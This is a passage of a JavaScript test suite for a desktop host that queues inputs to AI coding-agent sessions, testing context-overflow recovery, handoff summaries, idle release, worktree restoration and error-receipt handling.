    if (full) assert.deepEqual(live.sent, [r.marker(id).handoff + '\n\nnext']);
    assert.deepEqual(r.rows(id, 'error'), []);
    assert.equal(r.h.queue.projection(id).error, null);
    assert.equal(r.h.events.some(event => event.sessionId === id && event.type === 'error'), false);
  });
}

for (const { label, writeFails, fullHistory } of [
  { label: 'history reopens with one notice', writeFails: false, fullHistory: false },
  { label: 'notice write fails', writeFails: true, fullHistory: false },
  { label: 'full existing history rejects a short input', writeFails: false, fullHistory: true },
]) {
  test('L343 keeps the ordered queue moving after context overflow: ' + label, async t => {
    const r = await assembledRecovery(lifoCleanup(t));
    const id = 'context-full-notice';
    const firstText = fullHistory ? '继续' : 'first input';
    await r.db.createTask(id);
    if (fullHistory) {
      await r.db.persistMessage(id, { clientId: 'prior-input', role: 'user', content: 'Research the earlier material' });
      await r.db.persistMessage(id, { clientId: 'prior-output', role: 'assistant', content: 'Prior research and tool results' });
    }
    if (writeFails) r.db.db.exec(`CREATE TRIGGER reject_input_notice BEFORE UPDATE OF agent_meta ON messages
      WHEN NEW.agent_meta LIKE '%oversized-input-skipped%' BEGIN SELECT RAISE(ABORT, 'notice fixture write failed'); END;`);
    for (const [clientId, text] of [['original', firstText], ['next', 'second'], ['last', 'third']]) {
      await r.h.queue.enqueue(id, { clientId, text });
      if (clientId === 'original') await waitFor(() => r.h.maker.getSession(id)?.sent.length === 1);
    }
    const live = r.h.maker.getSession(id);
    if (fullHistory) {
      live.getUsageSnapshot = () => ({ contextTokens: 200_000, contextWindow: 200_000 });
      r.db.db.prepare('UPDATE sessions SET sdk_session_id = ? WHERE id = ?').run('history-before-overflow', id);
    }
    const durableInput = (await readMessagesList(id)).find(row => row.clientId === 'original');
    assert.ok(durableInput, 'the first send already has a durable user row');
    const { rowid: _historyOrder, ...originalRow } = durableInput;
    const data = fullHistory ? { ...OVERFLOW, message: 'maximum context length exceeded' } : OVERFLOW;
    const terminal = { type: 'error', data, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId };
    live.emit(terminal);
    live.emit(terminal);
    await waitFor(() => r.h.maker.getSession(id)?.sent.some(text => text.endsWith('second')));
    const nextRuntime = r.h.maker.getSession(id);
    const secondText = fullHistory ? r.marker(id).handoff + '\n\nsecond' : 'second';
    assert.equal(nextRuntime === live, !fullHistory);
    nextRuntime.emit({ type: 'done', data: {}, sessionTurnGeneration: nextRuntime.generation, sessionInstanceId: nextRuntime.instanceId });
    await waitFor(() => nextRuntime.sent.includes('third'));
    assert.deepEqual(live === nextRuntime ? live.sent : [...live.sent, ...nextRuntime.sent],
      [firstText, secondText, 'third']);
    await r.h.queue.dispose();
    const history = new Database(r.db.db.name, { readonly: true, fileMustExist: true });
    try {
      const users = history.prepare(`SELECT client_id, json_extract(agent_meta, '$.inputNotice') AS notice
        FROM messages WHERE session_id = ? AND role = 'user' AND rewind_at IS NULL ORDER BY rowid`).all(id);
      const notice = writeFails ? null : 'oversized-input-skipped';
      assert.deepEqual(users, [
        ...(fullHistory ? [{ client_id: 'prior-input', notice: null }] : []),
        { client_id: 'original', notice },
        { client_id: 'next', notice: null }, { client_id: 'last', notice: null },
      ]);
      const refreshed = r.h.events.filter(event => event.type === 'message_created' &&
        event.message?.agentMeta?.inputNotice === 'oversized-input-skipped');
      assert.deepEqual(refreshed.map(({ sessionId, messageId, message }) => ({ sessionId, messageId, message })),
        writeFails ? [] : [{ sessionId: id, messageId: originalRow.id,
          message: { ...originalRow, agentMeta: { ...originalRow.agentMeta, inputNotice: notice } } }]);
      const reopened = (await readMessagesList(id)).find(row => row.clientId === 'original');
      assert.equal(reopened.content, firstText);
      assert.equal(reopened.agentMeta?.inputNotice ?? null, notice);
    } finally {
      history.close();
    }
  });
}

test('context recovery assembly: a summary not yet sent when the Host restarts goes with the next send, once', { timeout: 30_000 }, async t => {
  const r = await assembledRecovery(t);
  const create = r.h.maker.createSession.bind(r.h.maker);
  let created = 0;
  r.h.maker.createSession = async (...args) => {
    if ((created += 1) === 2) throw new Error('engine unavailable');
    return create(...args);
  };
  await r.overflow('assembled-restart');
  await waitFor(() => r.rows('assembled-restart', 'error').length === 1);
  const { handoff, consumed } = r.marker('assembled-restart');
  assert.equal(consumed, false);
  await r.h.queue.dispose();
  const restarted = assembledRuntime(t, r.db);
  await restarted.h.queue.enqueue('assembled-restart', { clientId: 'after-restart', text: 'continue' });
  await waitFor(() => restarted.h.maker.sessions.get('assembled-restart')?.sent.length === 1);
  const session = restarted.h.maker.sessions.get('assembled-restart');
  assert.deepEqual(session.sent, [`${handoff}\n\ncontinue`]);
  await waitFor(() => r.marker('assembled-restart').consumed === true);
  session.emit({ type: 'done', data: {}, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
  await waitFor(() => !restarted.h.queue.projection('assembled-restart').running);
  await restarted.h.queue.enqueue('assembled-restart', { clientId: 'after-restart-2', text: 'and again' });
  await waitFor(() => session.sent.length === 2);
  assert.equal(session.sent[1], 'and again', 'sent once');
});

test('context recovery assembly: an engine switch summary left by the desktop goes with the Host\'s next send and its boundary is shown consumed', { timeout: 30_000 }, async t => {
  const db = await recoveryDatabase(t);
  await db.createTask('host-switch');
  db.db.prepare(`INSERT INTO messages (id, client_id, session_id, role, content, created_at)
    VALUES ('switch-row', 'switch-boundary', 'host-switch', 'agent_switch', ?, ?)`)
    .run(JSON.stringify({ handoff: 'SWITCH SUMMARY', consumed: false, fromAgentKind: 'codex' }), Date.now());
  const { h } = assembledRuntime(t, db);
  await h.queue.enqueue('host-switch', { clientId: 'host-switch-input', text: 'hello' });
  await waitFor(() => h.maker.sessions.get('host-switch')?.sent.length === 1);
  assert.deepEqual(h.maker.sessions.get('host-switch').sent, ['SWITCH SUMMARY\n\nhello']);
  await waitFor(() => h.events.some(event => event.type === 'message_created' && event.message?.clientId === 'switch-boundary'));
  const shown = h.events.filter(event => event.type === 'message_created' && event.message?.clientId === 'switch-boundary');
  assert.equal(shown.length, 1);
  assert.deepEqual(shown[0].message.content, { handoff: 'SWITCH SUMMARY', consumed: true, fromAgentKind: 'codex' });
  const stored = JSON.parse(db.db.prepare("SELECT content FROM messages WHERE client_id = 'switch-boundary'").get().content);
  assert.equal(stored.consumed, true);
});

test('context recovery assembly: an overflow of a closed kind takes the normal error path with the rollover assembled', { timeout: 30_000 }, async t => {
  const r = await assembledRecovery(t, { isContextRecoveryOpen: data => contextRecoveryKind(data) === 'oversized-history' });
  const first = await r.overflow('assembled-closed');
  await waitFor(() => r.rows('assembled-closed', 'error').length === 1);
  await waitFor(() => r.h.events.filter(event => event.sessionId === 'assembled-closed' && event.type === 'error').length === 1);
  for (let i = 0; i < 20; i += 1) await new Promise(resolve => setImmediate(resolve));
  assert.equal(r.rows('assembled-closed', 'context_rebuild').length, 0, 'no rebuild');
  assert.equal(r.h.maker.sessions.get('assembled-closed'), first, 'the runtime is not replaced');
  assert.match(r.h.queue.projection('assembled-closed').error, /prompt is too long/);
});

test('idle release: watchers scan once started and stop when the owner runtime is disposed', async t => {
  t.mock.timers.enable({ apis: ['setInterval'] });
  let scans = 0;
  const h = createHarness({ readClaudeIdleMinutes: () => 30 });
  h.maker.listActiveSessions = () => { scans += 1; return []; };
  t.mock.timers.tick(60_000);
  assert.equal(scans, 0, 'nothing scans before the runtime is ready');
  h.queue.startIdleRelease();
  t.mock.timers.tick(60_000);
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(scans, 3, 'the Claude, Codex and ACP watchers scan each minute');
  await h.queue.dispose();
  scans = 0;
  t.mock.timers.tick(120_000);
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(scans, 0, 'a disposed runtime scans no more');
});

test('idle release: a task still releases on schedule after a desktop hold', async t => {
  t = lifoCleanup(t);
  t.mock.timers.enable({ apis: ['setInterval'] });
  const db = await recoveryDatabase(t);
  const id = 'idle-after-hold';
  const sdkId = 'idle-native-session';
  await db.createTask(id);
  db.db.prepare('UPDATE sessions SET sdk_session_id = ? WHERE id = ?').run(sdkId, id);

  let now = 0;
  const h = createHarness({ readClaudeIdleMinutes: () => 1, idleReleaseClock: { monotonic: () => now, wall: () => now } });
  t.after(() => h.queue.dispose());
  h.queue.startIdleRelease();
  h.queue.holdForDesktop('Desktop is using the profile');
  assert.equal(await h.queue.releaseDesktopHold(), true);
  assert.equal(await h.queue.releaseDesktopHold(), true, 'a duplicate release has nothing to rebuild');

  const session = await h.maker.createSession({ id, agentKind: 'claude-code' });
  Object.assign(session, {
    sdkSessionId: sdkId, getStatus: () => 'active', listBackgroundTasks: () => [],
    countPendingWakeContinuations: () => 0, manageAsyncUserQuestions: () => ({ questions: [] }),
  });
  t.mock.timers.tick(60_000);
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(h.maker.getSession(id), session, 'the first scan starts the task’s idle clock');

  now = 60_000;
  t.mock.timers.tick(60_000);
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(h.maker.getSession(id), null, 'the next scan releases the idle task');
});

test('idle release: the Orca Worker watcher reads no settings while Desktop holds the profile', async t => {
  let reads = 0;
  const h = createHarness({ readClaudeIdleMinutes: () => 30, readOrcaWorkerIdleMinutes: () => { reads += 1; return 0; } });
  t.after(() => h.queue.dispose());
  h.queue.holdForDesktop('Desktop is using the profile');
  await h.queue.scanIdleRelease();
  assert.equal(reads, 0, 'a held profile is not read');
  assert.equal(await h.queue.releaseDesktopHold(), true);
  await h.queue.scanIdleRelease();
  assert.equal(reads, 1, 'the watcher resumes once the hold is released');
});

test('idle release: a Claude turn\'s start and end reach background-activity detection', async t => {
  t.mock.timers.enable({ apis: ['Date'], now: Date.parse('2026-11-15T00:00:00Z') });
  const { recordClaudeApiActivity, getClaudeSessionBackgroundActivity, resetClaudeBackgroundActivityForTests } =
    await import('../../../desktop/src/main/maker-host/claude-session-background-activity.ts');
  t.after(() => resetClaudeBackgroundActivityForTests());
  const h = createHarness();
  t.after(() => h.queue.dispose());
  await h.queue.enqueue('bg', { clientId: 'first', text: 'work' });
  await waitFor(() => h.maker.sessions.get('bg')?.sent.length === 1);
  const session = h.maker.sessions.get('bg');
  session.emit({ type: 'status', data: { isRunning: true } });
  recordClaudeApiActivity('native-bg', 'bg');
  assert.equal(getClaudeSessionBackgroundActivity('bg'), false, 'calls during the turn are the turn\'s own');
  session.emit({ type: 'done', data: {} });
  t.mock.timers.tick(5_000);
  recordClaudeApiActivity('native-bg', 'bg');
  assert.equal(getClaudeSessionBackgroundActivity('bg'), true, 'calls after the turn ended are background work');
});

test('ordinary remote input after an IM query uses the promoted checkout on a cold host', async t => {
  signInUnitOwner();
  const repo = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-im-query-'));
  t.after(() => rmSync(repo, { recursive: true, force: true }));
  const id = 'im-query';
  const checkout = path.join(repo, '.cindy-worktrees', 'owned');
  mkdirSync(checkout, { recursive: true });
  let workingDir = path.join(repo, '2026-12-12', id);
  const h = createHarness({
    statDirectory: undefined,
    readSession: async () => ({ id, status: 'active', agentKind: 'claude-code', model: 'm', workingDir,
      providerId: 'xd', permissionMode: 'ask', planModeEnabled: false }),
    promoteProjectQuery: async (sessionId, signal) => {
      assert.equal(sessionId, id);
      assert.ok(!signal?.aborted);
      workingDir = checkout;
      return checkout;
    },
  });
  t.after(() => h.queue.dispose());
  await h.queue.enqueue(id, { clientId: 'first', text: 'continue' });
  await waitFor(() => h.maker.getSession(id)?.sent.length || h.queue.projection(id).error);
  assert.equal(h.queue.projection(id).error ?? null, null);
  const entry = h.maker.sessions.get(id);
  assert.equal(entry.options.workingDir, checkout);
  assert.equal(entry.options.permissionMode, 'ask');
  assert.deepEqual(h.maker.getSession(id).sent, ['continue']);
});

test('a send restores the task through the send transaction before the turn is dispatched', async () => {
  const restores = [];
  let status = 'archived';
  let h;
  h = createHarness({
    readSession: async id => ({ id, status, agentKind: 'claude-code', model: 'm', workingDir: os.tmpdir(), providerId: 'xd' }),
    restoreArchivedSessionForSend: async id => {
      restores.push([id, h.maker.getSession(id)?.sent.length ?? 0]);
      status = 'active';
    },
  });
  try {
    await h.queue.enqueue('archived-task', { clientId: 'resumes', text: 'continue' }, undefined, {});
    await waitFor(() => h.maker.getSession('archived-task')?.sent.length === 1);
    assert.deepEqual(restores, [['archived-task', 0]]);
    assert.equal(h.maker.getSession('archived-task').sent.length, 1);
  } finally {
    await h.queue.dispose();
  }
});

test('a send to a task whose ordinary directory was deleted recreates it and carries the note once', async t => {
  const gone = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-gone-dir-'));
  rmSync(gone, { recursive: true, force: true });
  t.after(() => rmSync(gone, { recursive: true, force: true }));
  const h = createHarness({ statDirectory: undefined,
    readSession: async id => ({ id, status: 'active', agentKind: 'claude-code', model: 'm', workingDir: gone, providerId: 'xd',
      permissionMode: 'ask', planModeEnabled: false }) });
  t.after(() => h.queue.dispose());
  await enqueue(h, 'gone-dir', { clientId: 'first', text: 'first' });
  const session = h.maker.getSession('gone-dir');
  assert.equal(h.maker.sessions.get('gone-dir').options.workingDir, gone);
  assert.equal(existsSync(gone), true, 'the directory is recreated');
  assert.match(session.sent[0], /\[Working directory recovery\]\nThe working directory was missing\. Cindy recreated the directory/);
  assert.match(session.sent[0], /first$/);
  session.emit({ type: 'done', data: {} });
  await enqueueUntilSent(h, 'gone-dir', { clientId: 'second', text: 'second' }, 2);
  assert.equal(session.sent[1], 'second', 'the note is carried once');
});

test('a send to a task whose directory was in another owner\'s namespace does not recreate it', async t => {
  const root = getUserDataDir();
  const other = path.join(root, 'owners', 'another-owner-key', 'workspace', 'gone');
  t.after(() => rmSync(path.join(root, 'owners', 'another-owner-key'), { recursive: true, force: true }));
  const h = createHarness({ statDirectory: undefined,
    readSession: async id => ({ id, status: 'active', agentKind: 'claude-code', model: 'm', workingDir: other, providerId: 'xd',
      permissionMode: 'ask', planModeEnabled: false }) });
  t.after(() => h.queue.dispose());
  await h.queue.enqueue('other-owner-dir', { clientId: 'first', text: 'first' });
  await waitFor(() => h.queue.projection('other-owner-dir').error);
  assert.equal(existsSync(other), false, 'the other owner\'s folder is not recreated');
  assert.equal(h.maker.getSession('other-owner-dir') ?? null, null, 'no Agent started');
});

for (const readiness of ['ready', 'gone']) {
  test('archived ordinary task with removed worktree resumes only after host restoration: ' + readiness, async t => {
    signInUnitOwner();
    const id = 'resume-archived-' + readiness;
    const repo = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-archive-'));
    t.after(() => rmSync(repo, { recursive: true, force: true }));
    const worktree = path.join(repo, '.cindy-worktrees', id);
    let status = 'archived';
    const restored = [];
    const h = createHarness({
      statDirectory: undefined,
      readSession: async () => ({ id, status, agentKind: 'claude-code', model: 'm', workingDir: worktree,
        worktreePath: worktree, providerId: 'xd', permissionMode: 'ask', planModeEnabled: false }),
      restoreArchivedSessionForSend: async sessionId => { assert.equal(sessionId, id); status = 'active'; },
      restoreManagedWorktree: async (sessionId, directory) => {
        restored.push({ sessionId, directory, status });
        if (readiness === 'ready') mkdirSync(worktree, { recursive: true });
        return readiness;
      },
    });
    t.after(() => h.queue.dispose());
    await h.queue.enqueue(id, { clientId: 'continue-1', text: 'keep the input' }, undefined, {});
    await waitFor(() => h.maker.getSession(id)?.sent.length || h.queue.projection(id).error);
    assert.deepEqual(restored[0], { sessionId: id, directory: worktree, status: 'active' });
    if (readiness === 'ready') {
      assert.equal(h.maker.getSession(id)?.workDir, worktree);
      assert.equal(h.maker.getSession(id)?.sent.length, 1);
    } else {
      assert.equal(h.maker.getSession(id) ?? null, null);
      assert.equal(existsSync(worktree), false);
      assert.match(JSON.stringify(h.queue.projection(id)), /keep the input/);
    }
  });
}

test('a send to a task whose managed worktree is gone fails at once without a recovery directory', async t => {
  const repo = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-worktree-repo-'));
  t.after(() => rmSync(repo, { recursive: true, force: true }));
  const worktree = path.join(repo, '.cindy-worktrees', 'gone-tree');
  const h = createHarness({ statDirectory: undefined,
    readSession: async id => ({ id, status: 'active', agentKind: 'claude-code', model: 'm', workingDir: worktree, providerId: 'xd',
      permissionMode: 'ask', planModeEnabled: false }) });
  t.after(() => h.queue.dispose());
  await h.queue.enqueue('gone-tree', { clientId: 'first', text: 'first' });
  await waitFor(() => h.queue.projection('gone-tree').error);
  assert.match(h.queue.projection('gone-tree').error, /working directory is missing for session gone-tree/);
  assert.equal(h.maker.getSession('gone-tree') ?? null, null, 'no Agent started');
  assert.equal(existsSync(worktree), false);
  const dialogues = path.join(unitProfile, 'owners');
  const recoveryDirs = existsSync(dialogues)
    ? readdirSync(dialogues, { recursive: true }).filter(entry => String(entry).includes('worktree-recovery')) : [];
  assert.deepEqual(recoveryDirs, [], 'no "unrestored worktree" recovery directory');
});

async function notesFixture(t) {
  t = lifoCleanup(t);
  const db = await recoveryDatabase(t);
  const stored = { model: 'model-a' };
  const h = createHarness({ persistMessage: db.persistMessage, getOwner: getCurrentDbClientSnapshot,
    readSession: async id => ({ id, status: 'active', agentKind: 'codex', model: stored.model, workingDir: db.root,
      providerId: 'xd', permissionMode: 'ask', planModeEnabled: false }) });
  t.after(() => h.queue.dispose());
  return { db, h, stored };
}

test('a send carries the open steps of an interrupted Codex plan', { timeout: 30_000 }, async t => {
  const { db, h } = await notesFixture(t);
  await db.createTask('plan-task');
  db.db.prepare("UPDATE sessions SET agent_kind = 'codex' WHERE id = 'plan-task'").run();
  await writeCodexPlanUpdate('plan-task', { turnId: 'turn-1', plan: [
    { step: 'Read the code', status: 'completed' }, { step: 'Write the fix', status: 'in_progress' }] });
  await markCodexPlanInterrupted('plan-task', 'turn-1');
  await enqueue(h, 'plan-task', { clientId: 'next', text: 'continue' });
  const sent = h.maker.getSession('plan-task').sent[0];
  assert.ok(sent.includes(buildPlanReconcileNote({ openSteps: ['Write the fix'], totalSteps: 2 })), sent);
  assert.match(sent, /continue$/);
});

for (const reason of ['end_turn', 'cancelled']) {
  test(`ACP plan snapshots settle one row on ${reason} and survive a scheduler turn`, { timeout: 30_000 }, async t => {
    t = lifoCleanup(t);
    const db = await recoveryDatabase(t);
    const id = 'acp-plan';
    await db.createTask(id);
    db.db.prepare("UPDATE sessions SET agent_kind = 'acp' WHERE id = ?").run(id);
    const { h } = assembledRuntime(t, db, {
      readSession: async () => ({ id, status: 'active', agentKind: 'acp', model: 'fixture',
        workingDir: db.root, providerId: 'fixture', permissionMode: 'ask', planModeEnabled: false }),
    });
    await enqueue(h, id, { clientId: 'first', text: 'work' });
    const session = h.maker.getSession(id);
    const owner = 'prompt-one';
    const plan = [{ step: 'Read', status: 'completed' }, { step: 'Ship', status: 'pending' }];
    for (const entries of [plan.slice(1), plan]) {
      session.emit({ type: 'tool_use', data: { runtimeActivity: 'snapshot', toolUseId: `plan:${owner}`,
        toolName: 'update_plan', input: { plan: entries } } });
    }
    session.emit({ type: 'done', data: { type: 'acp/prompt_end', stopReason: reason, acpPlanTurnId: owner } });
    await waitFor(() => !h.queue.projection(id).turnInProgress);
    const rows = () => db.db.prepare("SELECT content FROM messages WHERE session_id = ? AND role = 'tool_use'").all(id);
    assert.equal(rows().length, 1);
    const content = JSON.parse(rows()[0].content);
    assert.deepEqual(content.input.plan, plan);
    if (reason === 'end_turn') assert.equal(content.terminalPlanSnapshot, true);
    else assert.equal(content.turnCompleted, false);
    const snapshot = JSON.parse(db.db.prepare("SELECT codex_plan_json FROM sessions WHERE id = ?").get(id).codex_plan_json);
    assert.deepEqual(snapshot, { turnId: owner, plan, state: reason === 'end_turn' ? 'sealed' : 'interrupted' });
    const note = buildPlanReconcileNote({ openSteps: ['Ship'], totalSteps: 2 });
    await h.queue.schedulerQueue().enqueuePrompt(scheduledInput({ sessionId: id }));
    await waitFor(() => session.sent.length === 2);
    assert.ok(!session.sent.at(-1).includes(note));
    session.emit({ type: 'done', data: { type: 'acp/prompt_end', stopReason: 'end_turn' } });
    await waitFor(() => !h.queue.projection(id).turnInProgress);
    assert.deepEqual(JSON.parse(rows()[0].content), content);
    await enqueueUntilSent(h, id, { clientId: 'ordinary', text: 'continue' }, 3);
    assert.equal(session.sent.at(-1).includes(note), reason === 'cancelled');
    assert.ok(!session.sent.at(-1).includes(buildCompletedPlanGuardNote()));
  });
}

test('a send after a goal verdict, with no running goal, carries the inactive-goal note', { timeout: 30_000 }, async t => {
  const { db, h } = await notesFixture(t);
  await db.createTask('goal-task');
  await db.persistMessage('goal-task', { clientId: 'verdict', role: 'assistant',
    content: 'Done.\n```json\n{"goal_status":"achieved","reason":"all set"}\n```' });
  await enqueue(h, 'goal-task', { clientId: 'next', text: 'one more thing' });
  const sent = h.maker.getSession('goal-task').sent[0];
  assert.ok(sent.startsWith(buildGoalInactiveNote()), sent);
});

test('a dispatched user turn records its model, and a changed model adds one model-change card', { timeout: 30_000 }, async t => {
  const { db, h, stored } = await notesFixture(t);
  await db.createTask('model-task');
  await enqueue(h, 'model-task', { clientId: 'first', text: 'first' });
  const session = h.maker.getSession('model-task');
  const meta = clientId => JSON.parse(db.db.prepare('SELECT agent_meta FROM messages WHERE session_id = ? AND client_id = ?')
    .get('model-task', clientId)?.agent_meta ?? 'null');
  await waitFor(() => meta('first')?.executionModel);
  assert.deepEqual(meta('first').executionModel, { agentKind: 'codex', model: 'model-a', providerId: 'xd' });
  session.emit({ type: 'done', data: {} });
  stored.model = 'model-b';
  await h.queue.enqueue('model-task', { clientId: 'second', text: 'second' });
  await waitFor(() => meta('model-change:second'));
  assert.equal(meta('second').executionModel.model, 'model-b');
  assert.deepEqual(Object.keys(meta('model-change:second')), ['modelChange']);
  assert.equal(db.db.prepare("SELECT count(*) AS n FROM messages WHERE session_id = 'model-task' AND client_id LIKE 'model-change:%'").get().n, 1);
});

async function undispatchedFixture(t, failure, beforeErrorWrite, readOwnerStamp = getActiveDataOwnerPushStamp) {
  t = lifoCleanup(t);
  const db = await recoveryDatabase(t);
  const h = createHarness({ async persistMessage(id, row, options) {
    if (row.role === 'error') await beforeErrorWrite?.();
    return db.persistMessage(id, row, options);
  }, getOwner: getCurrentDbClientSnapshot, readOwnerStamp,
    readSession: async id => ({ id, status: 'active', agentKind: 'claude-code', model: 'm', workingDir: db.root,
      providerId: 'xd', permissionMode: 'ask', planModeEnabled: false }) });
  t.after(() => h.queue.dispose());
  if (!failure) return { db, h };
  const create = h.maker.createSession.bind(h.maker);
  h.maker.createSession = async opts => {
    const session = await create(opts);
    session.send = async (_text, sendOpts = {}) => {
      sendOpts.onTurnReserved?.(++session.generation);
      await sendOpts.beforeProviderStart?.();
      await sendOpts.onAccepted?.(sendOpts.signal);
      throw new Error(failure);
    };
    return session;
  };
  return { db, h };
}

for (const { source, change } of [
  { source: 'native', change: 'none' },
  { source: 'coordinator', change: 'none' },
  { source: 'coordinator', change: 'owner generation' },
  { source: 'coordinator', change: 'profile hold' },
]) {
  test('accepted tail recovery settles the committed ' + source + ' error with boundary ' + change, { timeout: 30_000 }, async t => {
    const writing = Promise.withResolvers();
    const release = Promise.withResolvers();
    const cleared = Promise.withResolvers();
    let generationBump = 0;
    const readStamp = () => {
      const stamp = getActiveDataOwnerPushStamp();
      return { ...stamp, ownerGeneration: stamp.ownerGeneration + generationBump };
    };
    const { db, h } = await undispatchedFixture(t, source === 'coordinator' && 'vendor failed', async () => {
      writing.resolve();
      await release.promise;
    }, readStamp);
    const id = 'dismiss-before-commit';
    await db.createTask(id);
    try {
      if (source === 'native') {
        await enqueue(h, id, { clientId: 'first', text: 'hello' });
        const session = h.maker.getSession(id);
        session.emit({ type: 'error', data: { isTerminal: true, message: 'vendor failed' },
          sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
      } else await h.queue.enqueue(id, { clientId: 'first', text: 'hello' });
      await writing.promise;
      const before = h.queue.projection(id);
      assert.equal(before.errorPersistId, null);
      if (source === 'coordinator') assert.equal(before.errorInstanceId, undefined);
      assert.deepEqual(db.errorRows(id), []);
      const invoke = createHostService({ input: h.queue });
      const stale = await invoke('/api/input/clear-error', { sessionId: id, expectedTailRecoveryId: 'stale' });
      assert.equal(stale.body.tailRecovery.id, before.tailRecovery.id);
      t.after(h.onHubEvent(event => {
        if (event.type === 'input_projection' && event.sessionId === id && event.projection.error === null) cleared.resolve();
      }));
      const response = invoke('/api/input/clear-error', { sessionId: id, expectedTailRecoveryId: before.tailRecovery.id });
      await cleared.promise;
      assert.equal(h.queue.projection(id).error, null);
      if (change === 'owner generation') generationBump++;
      if (change === 'profile hold') h.queue.holdForDesktop('fixture hold');
      release.resolve();
      assert.equal((await response).status, 200);
      const row = db.db.prepare("SELECT content FROM messages WHERE session_id = ? AND role = 'error'").get(id);
      assert.equal(Boolean(JSON.parse(row.content).dismissed), change === 'none');
      const updates = h.events.filter(event => event.type === 'message_created' && event.message?.role === 'error');
      assert.equal(updates.length, change === 'none' ? 1 : 0);
      if (change === 'none') assert.deepEqual(updates[0].ownerStamp, readStamp());
    } finally {
      release.resolve();
    }
  });
}

test('a repeated terminal error cannot replace the receipt before or after it commits', { timeout: 30_000 }, async t => {
  const writing = Promise.withResolvers();
  const release = Promise.withResolvers();
  const committed = Promise.withResolvers();
  const { db, h } = await undispatchedFixture(t, false, async () => {
    writing.resolve();
    await release.promise;
  });
  const id = 'duplicate-terminal-receipt';
  t.after(h.onHubEvent(event => {
    if (event.type === 'error_persisted' && event.sessionId === id) committed.resolve(event);
  }));
  await db.createTask(id);
  await enqueue(h, id, { clientId: 'first', text: 'hello' });
  const session = h.maker.getSession(id);
  const emitError = message => session.emit({ type: 'error', data: { isTerminal: true, message },
    sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
  emitError('first error');
  let instance;
  try {
    await writing.promise;
    instance = h.queue.projection(id).errorInstanceId;
    assert.equal(typeof instance, 'string');
    assert.deepEqual(db.errorRows(id), []);
    emitError('duplicate before commit');
    assert.equal(h.queue.projection(id).errorInstanceId, instance);
  } finally {
    release.resolve();
  }
  const receipt = await committed.promise;
  assert.equal(receipt.errorInstanceId, instance);
  emitError('duplicate after commit');
  assert.equal(h.queue.projection(id).errorInstanceId, instance);
  assert.equal(h.queue.readErrorBinding(id, instance), receipt.persistId);
  assert.equal(db.errorRows(id).length, 1);
  const { tailRecovery } = h.queue.projection(id);
  assert.ok(tailRecovery?.id);
  await h.queue.clearError(id, { expectedTailRecoveryId: tailRecovery.id });
  const row = db.db.prepare("SELECT content FROM messages WHERE session_id = ? AND role = 'error'").get(id);
  assert.equal(JSON.parse(row.content).dismissed, true);

  await enqueueUntilSent(h, id, { clientId: 'second', text: 'new turn' }, 2);
  emitError('a new turn failed');
  const nextInstance = h.queue.projection(id).errorInstanceId;
  assert.equal(typeof nextInstance, 'string');
  assert.notEqual(nextInstance, instance);
  await waitFor(() => Boolean(h.queue.readErrorBinding(id, nextInstance)));
  assert.notEqual(h.queue.readErrorBinding(id, nextInstance), receipt.persistId);
  assert.equal(db.errorRows(id).length, 2);
});

for (const first of ['done', 'error']) {
  test('a provider-initiated failure is delivered after a same-generation ' + first, async t => {
    const h = createHarness();
    t.after(() => h.queue.dispose());
    const id = 'provider-initiated-receipt';
    await enqueue(h, id, { clientId: 'first', text: 'start work' });
    const session = h.maker.getSession(id);
    const meta = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId };
    let providerTurnRevision = 0;
    session.getProviderInitiatedTurnRevision = () => providerTurnRevision;
    session.emit({ type: first, data: first === 'error' ? { message: 'first error', isTerminal: true } : {}, ...meta });
    await waitFor(() => !h.queue.isTurnRunning(id));
    const prior = h.queue.projection(id).errorInstanceId;
    providerTurnRevision++;
    session.emit({ type: 'text', data: { text: 'new work' }, ...meta });
    session.emit({ type: 'error', data: { message: 'new work failed', isTerminal: true }, ...meta });
    const failure = h.queue.projection(id);
    assert.equal(failure.error, 'new work failed');
    assert.equal(typeof failure.errorInstanceId, 'string');
    assert.notEqual(failure.errorInstanceId, prior);
    session.emit({ type: 'error', data: { message: 'duplicate failure', isTerminal: true }, ...meta });
    assert.equal(h.queue.projection(id).errorInstanceId, failure.errorInstanceId);
  });
}

test('a duplicate terminal during retry preparation preserves the previous committed receipt', { timeout: 30_000 }, async t => {
  const { db, h } = await undispatchedFixture(t, false);
  const id = 'receipt-before-retry-reservation';
  await db.createTask(id);
  await enqueue(h, id, { clientId: 'first', text: 'start work' });
  const session = h.maker.getSession(id);
  const generation = session.generation;
  const error = { type: 'error', data: { message: 'provider failed', isTerminal: true },
    sessionTurnGeneration: generation, sessionInstanceId: session.instanceId };
  session.emit(error);
  await waitFor(() => !h.queue.isTurnRunning(id));
  const { errorInstanceId, errorPersistId } = h.queue.projection(id);
  assert.ok(errorInstanceId && errorPersistId);
  const preparing = Promise.withResolvers();
  const resume = Promise.withResolvers();
  const send = session.send.bind(session);
  session.send = async (...args) => {
    preparing.resolve();
    await resume.promise;
    return send(...args);
  };
  const retry = h.queue.retryLastError(id);
  try {
    await preparing.promise;
    assert.equal(session.generation, generation);
    assert.equal(h.queue.readErrorBinding(id, errorInstanceId), errorPersistId);
    session.emit(error);
    assert.equal(h.queue.readErrorBinding(id, errorInstanceId), errorPersistId);
    session.emit({ ...error, sessionTurnGeneration: undefined });
    assert.equal(h.queue.readErrorBinding(id, errorInstanceId), errorPersistId);
    assert.equal(db.errorRows(id).length, 1);
  } finally {
    resume.resolve();
    await retry;
  }
});

test('a stored user turn that fails to dispatch exposes only a committed error receipt in Host projections', { timeout: 30_000 }, async t => {
  const writing = Promise.withResolvers();
  const release = Promise.withResolvers();
  const committed = Promise.withResolvers();
  const { db, h } = await undispatchedFixture(t, 'vendor failed', async () => {
    writing.resolve();
    await release.promise;
  });
  const id = 'undispatched';
  t.after(h.onHubEvent(event => {
    if (event.type === 'error_persisted' && event.sessionId === id) committed.resolve(event);
  }));
  await db.createTask(id);
